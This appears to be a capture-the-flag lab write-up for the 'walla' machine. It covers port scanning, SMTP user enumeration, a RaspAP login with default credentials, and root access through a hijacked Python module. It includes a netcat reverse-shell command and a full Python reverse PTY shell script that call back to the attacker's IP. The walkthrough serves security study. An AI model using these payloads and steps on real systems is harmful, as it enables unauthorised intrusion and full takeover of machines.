## Initial Foothold

```
PORT      STATE SERVICE    VERSION
22/tcp    open  ssh        OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
23/tcp    open  telnet     Linux telnetd
25/tcp    open  smtp       Postfix smtpd
|_smtp-commands: walla, PIPELINING, SIZE 10240000, VRFY, ETRN, STARTTLS, ENHANCEDSTATUSCODES, 8BITMIME, DSN, SMTPUTF8, CHUNKING
53/tcp    open  tcpwrapped
422/tcp   open  ssh        OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
8091/tcp  open  jamlink?
42042/tcp open  ssh        OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 02:71:5d:c8:b9:43:ba:6a:c8:ed:15:c5:6c:b2:f5:f9 (RSA)
|   256 f3:e5:10:d4:16:a9:9e:03:47:38:ba:ac:18:24:53:28 (ECDSA)
|_  256 02:4f:99:ec:85:6d:79:43:88:b2:b5:7c:f0:91:fe:74 (ED25519)
Service Info: Host:  walla; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
Ports
- 25 (smtp) - Enumerate users
```
┌──(kali㉿kali)-[~/offsec/walla]
└─$ smtp-user-enum -M VRFY -U /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -t 192.168.112.97 
Starting smtp-user-enum v1.2 ( http://pentestmonkey.net/tools/smtp-user-enum )

 ----------------------------------------------------------
|                   Scan Information                       |
 ----------------------------------------------------------

Mode ..................... VRFY
Worker Processes ......... 5
Usernames file ........... /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
Target count ............. 1
Username count ........... 8295455
Target TCP port .......... 25
Query timeout ............ 5 secs
Target domain ............ 

######## Scan started at Tue Dec  1 11:23:18 2026 #########
192.168.112.97: mail exists
192.168.112.97: root exists
192.168.112.97: terry exists
192.168.112.97: news exists
192.168.112.97: man exists
192.168.112.97: bin exists
192.168.112.97: games exists
192.168.112.97: nobody exists
192.168.112.97: walter exists
192.168.112.97: backup exists
192.168.112.97: daemon exists
192.168.112.97: proxy exists
192.168.112.97: Terry exists
192.168.112.97: list exists
192.168.112.97: TERRY exists
192.168.112.97: Man exists
192.168.112.97: Daemon exists
192.168.112.97: postmaster exists
192.168.112.97: paige exists
192.168.112.97: sys exists
192.168.112.97: Proxy exists
192.168.112.97: janis exists
192.168.112.97: Marc%20Ludlum 454 4.7.1 <Marc%20Ludlum>: Relay access denied..
192.168.112.97: Walter exists
192.168.112.97: Nobody exists
192.168.112.97: checkit! 454 4.7.1 <checkit!>: Relay access denied..
192.168.112.97: MAIL exists
192.168.112.97: Klassen! 454 4.7.1 <Klassen!>: Relay access denied..
...
...
```

- 8091 (web) - somehow my nmap scan did not show that its RaspAP
```
- ┌──(kali㉿kali)-[~/offsec/walla]
└─$ nmap -p 8091 --script +http-title,+http-headers 192.168.112.97
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-01 11:54 -0500
Nmap scan report for 192.168.112.97
Host is up (0.011s latency).

PORT     STATE SERVICE
8091/tcp open  jamlink
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
| http-headers: 
|   Set-Cookie: PHPSESSID=5lteq0e7r4ppngfespfjlnoi9e; path=/
|   Expires: Thu, 19 Nov 1981 08:52:00 GMT
|   Cache-Control: no-store, no-cache, must-revalidate
|   Pragma: no-cache
|   WWW-Authenticate: Basic realm="RaspAP"
|   Content-type: text/html; charset=UTF-8
|   Content-Length: 15
|   Connection: close
|   Date: Tue, 01 Dec 2026 16:54:04 GMT
|   Server: lighttpd/1.4.53
|   
|_  (Request type: GET)

Nmap done: 1 IP address (1 host up) scanned in 0.80 seconds

┌──(kali㉿kali)-[~/offsec/walla]
└─$ curl -v http://192.168.112.97:8091/
*   Trying 192.168.112.97:8091...
* Established connection to 192.168.112.97 (192.168.112.97 port 8091) from 192.168.45.205 port 42874 
* using HTTP/1.x
> GET / HTTP/1.1
> Host: 192.168.112.97:8091
> User-Agent: curl/8.20.0
> Accept: */*
> 
* Request completely sent off
< HTTP/1.1 401 Unauthorized
< Set-Cookie: PHPSESSID=492ffd4i7ubhec4eajuo6vf49j; path=/
< Expires: Thu, 19 Nov 1981 08:52:00 GMT
< Cache-Control: no-store, no-cache, must-revalidate
< Pragma: no-cache
< WWW-Authenticate: Basic realm="RaspAP"
< Content-type: text/html; charset=UTF-8
< Content-Length: 15
< Date: Tue, 01 Dec 2026 16:54:25 GMT
< Server: lighttpd/1.4.53
< 
Not authorized
* Connection #0 to host 192.168.112.97:8091 left intact
```

From google, RaspAP default credentials is `admin:secret`. We login to the admin page and head towards console. 
Throw a reverse shell back to penelope at port 422.
```
user@192.168.112.97 ~$ nc 192.168.45.205 422 -e /bin/sh
```
## Privesc
- `sudo -l` - 
```
Matching Defaults entries for www-data on walla:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User www-data may run the following commands on walla:
    (ALL) NOPASSWD: /sbin/ifup
    (ALL) NOPASSWD: /usr/bin/python /home/walter/wifi_reset.py
    (ALL) NOPASSWD: /bin/systemctl start hostapd.service
    (ALL) NOPASSWD: /bin/systemctl stop hostapd.service
    (ALL) NOPASSWD: /bin/systemctl start dnsmasq.service
    (ALL) NOPASSWD: /bin/systemctl stop dnsmasq.service
    (ALL) NOPASSWD: /bin/systemctl restart dnsmasq.service
www-data@walla:/home/walter$ nano wifi_reset.py 
Unable to create directory /var/www/.local/share/nano/: No such file or directory
It is required for saving/loading search history or cursor positions.
```
- Check SUID -
```
www-data@walla:/home/walter$ find / -perm -u=s -type f 2>/dev/null
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/fusermount
/usr/bin/chfn
/usr/bin/vmware-user-suid-wrapper
/usr/bin/umount
/usr/bin/su
/usr/bin/chsh
/usr/bin/newgrp
/usr/bin/mount
/usr/bin/pkexec
/usr/bin/passwd
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/openssh/ssh-keysign
/usr/lib/eject/dmcrypt-get-device
```
- Check capabilities -
```
www-data@walla:/home/walter$ /usr/sbin/getcap -r / 2>/dev/null  
/usr/bin/ping = cap_net_raw+ep
```

The python command looks suspicious. Looks like we are missing a wificontroller module.
```
www-data@walla:/tmp$ python /home/walter/wifi_reset.py
[!] ERROR: Unable to load wificontroller module.
```

From
https://github.com/infodox/python-pty-shells/blob/master/tcp_pty_backconnect.py
We grab a python script and edit it. Add in functions that wifi_reset.py uses, stop, reset, start.
```
#!/usr/bin/python2
"""
Reverse Connect TCP PTY Shell - v1.0
infodox - insecurety.net (2013)

Gives a reverse connect PTY over TCP.

For an excellent listener use the following socat command:
socat file:`tty`,echo=0,raw tcp4-listen:PORT

Or use the included tcp_pty_shell_handler.py
"""
import os
import pty
import socket

lhost = "192.168.45.205" # XXX: CHANGEME
lport = 8091 # XXX: CHANGEME

def conn():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((lhost, lport))
    os.dup2(s.fileno(),0)
    os.dup2(s.fileno(),1)
    os.dup2(s.fileno(),2)
    os.putenv("HISTFILE",'/dev/null')
    pty.spawn("/bin/bash")
    s.close()
    
def stop(a, b):  
    conn()  
  
def reset(a, b):  
    conn()  
  
def start(a, b):  
    conn()  
  
def main():  
    conn()	
	
if __name__ == "__main__":
    main()
```

Reverse shell caught as root.